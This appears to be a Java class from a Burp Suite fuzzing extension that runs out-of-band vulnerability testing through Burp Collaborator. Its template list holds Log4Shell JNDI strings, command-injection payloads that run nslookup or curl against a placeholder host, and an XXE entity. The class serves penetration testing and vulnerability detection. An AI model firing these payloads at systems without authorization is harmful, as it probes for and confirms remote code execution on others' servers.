package paramstorm.engine;

import burp.api.montoya.collaborator.CollaboratorClient;
import burp.api.montoya.collaborator.CollaboratorPayload;
import burp.api.montoya.collaborator.Interaction;
import paramstorm.core.FuzzResult;

import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Out-of-band testing via Burp Collaborator: generate unique collaborator domains, embed them
 * in OOB payloads, and later poll for interactions (DNS/HTTP/SMTP) that prove the target reached
 * our server — i.e. blind SSRF / RCE / Log4Shell / XXE.
 */
public final class OobSession {

    /** Placeholder replaced by a fresh collaborator domain in each template. */
    public static final String HOST = "OOBHOST";

    /** OOB payloads that make a vulnerable backend call out to the collaborator domain. */
    public static final List<String> TEMPLATES = List.of(
            "http://OOBHOST/",
            "//OOBHOST/",
            "http://OOBHOST",
            "https://OOBHOST/",
            "${jndi:ldap://OOBHOST/a}",
            "${jndi:dns://OOBHOST/a}",
            ";nslookup OOBHOST;",
            "|nslookup OOBHOST",
            "$(nslookup OOBHOST)",
            "`nslookup OOBHOST`",
            ";curl http://OOBHOST;",
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://OOBHOST/\">]><r>&x;</r>");

    private final CollaboratorClient client;
    private final Map<String, FuzzResult> byInteractionId = new ConcurrentHashMap<>();
    private volatile List<String> templates = TEMPLATES;

    public OobSession(CollaboratorClient client) {
        this.client = client;
    }

    /** OOB payload templates to send (each contains {@link #HOST}); set from the enabled OOB presets. */
    public void setTemplates(List<String> templates) {
        this.templates = (templates == null || templates.isEmpty()) ? TEMPLATES : templates;
    }

    public List<String> templates() {
        return templates;
    }

    /** A freshly generated collaborator payload: its interaction id + the domain to embed. */
    public record Generated(String id, String domain) {
    }

    public Generated generate() {
        CollaboratorPayload p = client.generatePayload();
        return new Generated(p.id().toString(), p.toString());
    }

    /** A representative collaborator domain for display only (not tracked). */
    public String sampleDomain() {
        return client.generatePayload().toString();
    }

    /** Remember which result owns a generated collaborator id, to correlate interactions later. */
    public void track(String interactionId, FuzzResult owner) {
        byInteractionId.put(interactionId, owner);
    }

    /**
     * Poll the collaborator server; mark results whose domain received an interaction as OOB
     * and return the newly confirmed results (so the UI can refresh / alert).
     */
    public List<FuzzResult> poll() {
        List<FuzzResult> confirmed = new ArrayList<>();
        for (Interaction interaction : client.getAllInteractions()) {
            FuzzResult owner = byInteractionId.get(interaction.id().toString());
            if (owner != null && !owner.isOob()) {
                owner.setOob(true);
                confirmed.add(owner);
            }
        }
        return confirmed;
    }

    public boolean hasPending() {
        return !byInteractionId.isEmpty();
    }
}
